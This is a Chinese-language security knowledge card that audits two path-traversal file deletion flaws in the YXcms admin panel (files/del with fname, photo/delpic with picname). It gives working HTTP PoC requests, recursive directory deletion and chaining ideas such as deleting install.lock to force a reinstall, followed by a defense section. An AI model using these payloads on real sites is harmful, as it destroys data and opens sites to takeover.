---
id: web-php-yxcms-admin-files-del-photo-delpic-arbitrary-file-delete
title: YXcms 后台两处任意文件删除：files/del 的 fname 逗号转斜杠并递归 del_dir、photo/delpic 的 picname 直拼双 unlink
type: scenario
domain: web
path: web/php
technique: yxcms-admin-file-delete-path-traversal-unlink
aliases:
- YXcms 任意文件删除
- YXcms files/del
- YXcms delpic
- fname 逗号转斜杠
- del_dir 递归删除
- picname 路径穿越删除
tags:
- php
- file-delete
- arbitrary-file-deletion
- unlink
- path-traversal
- cms
- yxcms
- source-audit
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V840
  verified_at: '2026-11-16T01:38:50+08:00'
  notes: 已对照原文与16张图核对：files/del 的 in()/str_replace(',','/')/ROOT_PATH.'upload'./del_dir 递归与 photo/delpic 双 unlink 源码均与原文一致；图09 放大核对 fname=../../1.txt（09_fname2 裁剪图确认）响应 1，图11 picname=../../1.txt 响应『缩略图不存在~』均吻合；版本按原文 1.4.7（源码路径 1.4.6）标注。未验证点：未本地复现；frontmatter 无 sources/source_url。
---

## 一句话结论

YXcms 后台有两处删除功能把用户参数拼进文件路径后直接 `unlink`：上传文件管理的 `admin/files/del` 对 GET `fname` 只做 `htmlspecialchars`/`addslashes`（不处理 `../`），还把逗号替换成斜杠，路径若为目录则用 `del_dir()` 递归删除；图集管理的 `admin/photo/delpic` 对 POST `picname` 完全不处理，先删 `$uploadpath.$picname` 再删 `$uploadpath.'thumb_'.$picname`。管理员会话下可用 `../` 穿越删除站点任意可写文件（含目录递归删除），如 `install.lock`、配置文件、其它站点文件。

## 原理

- **通用输入过滤不防路径穿越**：`in()` 只做 `trim`、`htmlspecialchars`、`addslashes`，`addslashes` 转义的是引号/反斜杠/空字节，不会移除 `../`；`htmlspecialchars` 只处理 `<>&"'`。因此 `fname`/`picname` 里的 `../` 原样保留。
- **files/del**：`$dirs = in($_GET['fname']); $dirs = str_replace(',', '/', $dirs); $dirs = ROOT_PATH.'upload'.$dirs;` 之后 `is_dir($dirs)` 成立就调用 `del_dir($dirs)` 递归遍历删除目录内全部文件并 `rmdir`；否则 `file_exists($dirs)` 成立就 `unlink($dirs)`。路径可控且 `unlink`/`del_dir` 前没有 `realpath` 归一化或白名单校验，`../../` 可跳出 `upload` 目录。
  - 逗号替换斜杠意味着 `..,..,1.txt` 与 `../../1.txt` 等价，可在不方便直接写斜杠或被 WAF 拦 `../` 时使用。
  - `del_dir` 是递归删除：`while(readdir)` 里对子项 `is_dir()? del_dir(): @unlink()`，最后 `@rmdir($dir)`，所以传一个目录路径可清空整个目录。
- **photo/delpic**：`$picname=$_POST['picname']; $path=$this->uploadpath; if(file_exists($path.$picname)) @unlink($path.$picname);` 成功后继续 `if(file_exists($path.'thumb_'.$picname)) @unlink(...)`。`picname` 零过滤，`../../` 穿越即可删除任意文件；第二个 `thumb_` 前缀路径是否删除成功不影响原文件已被删除的结果。
- **为什么成立**：文件删除属于高危写操作，安全前提是路径必须限制在 `upload` 目录内（`realpath` 后前缀比对）；这里只做了面向 SQL/XSS 的输入转义，与路径安全无关，属于「用了错的过滤器」。

## 触发条件

- 攻击者已登录 YXcms 后台（两处均在 `admin` 控制器；文章环境 YXcmsApp 1.4.7，源码标注 1.4.6 路径）；
- `ROOT_PATH.'upload'.$dirs`（files/del）或 `$this->uploadpath.$picname`（photo/delpic）拼接后的路径可被 `../` 穿越到目标文件；
- Web 进程对目标文件/目录有删除权限；
- 目标未对 `fname`/`picname` 做路径归一化或白名单（原版默认无）。

## 利用步骤

1. 登录后台，获取会话 Cookie（文章请求中为 `yx_auth`）。
2. 任意文件删除（单文件）：`GET /index.php?r=admin/files/del&fname=../../1.txt`，响应 `1` 表示删除成功；也可用 `fname=..,..,1.txt`。
3. 目录递归删除：把 `fname` 指向一个目录（如 `fname=../data`），`del_dir()` 会删除目录内所有文件并 `rmdir`。
4. 图集处删除：`POST /index.php?r=admin/photo/delpic`，`picname=../../1.txt`；原图删除后若 `thumb_../../1.txt` 不存在会返回「缩略图不存在~」，此时原文件已被删除（文章截图现象）。
5. 结合其它漏洞：删除 `install.lock` 触发重装、删除 `.htaccess` 绕过限制、删除缓存/配置制造拒绝服务或配合文件包含等。

## PoC

```http
GET /YXCMS_v1.4.7/index.php?r=admin/files/del&fname=../../1.txt HTTP/1.1
Host: 127.0.0.1
Cookie: <yx_auth 管理员会话>
```

（`1.txt` 按文章在站点根目录创建；响应体 `1` 表示删除成功。）

```http
POST /YXCMS_v1.4.7/index.php?r=admin/photo/delpic HTTP/1.1
Host: 127.0.0.1
Cookie: <yx_auth 管理员会话>
Content-Type: application/x-www-form-urlencoded
Content-Length: 19

picname=../../1.txt
```

（响应「缩略图不存在~」时原图已被删除。）

## 变体与关联

- **同类 CMS 后台删除**：BlueCMS `face_pic3`/`lit_pic` 双 unlink（[[web-php-bluecms-user-face-pic3-lit-pic-arbitrary-file-delete]]）、wuzhicms 附件 del（[[web-php-wuzhicms-attachment-del-url-arbitrary-file-delete]]）都是「后台参数直拼路径 + unlink」；本卡差异在 `str_replace(',', '/')` 与 `del_dir` 递归删除目录。
- **与 YXcms 写文件组合**：后台模板文件写入可 getshell（[[web-php-rce-yxcms-default-admin-template-file-webshell]]），文件删除可清理痕迹或删除安全文件。

## 检测与防御

- 删除前将路径 `realpath()` 归一化并与允许目录前缀比较；拒绝包含 `../`、`..\\`、空字节、绝对路径的输入；不要用 `str_replace` 把逗号等字符转换成路径分隔符。
- 目录删除接口做二次确认与权限校验，限制可删除的目录范围；Web 进程使用最小权限账户，关键文件（`install.lock`、配置、`.htaccess`）设为不可删除。
- 审计日志记录删除操作的原始参数、归一化路径与结果；对后台删除接口做频率限制与告警。
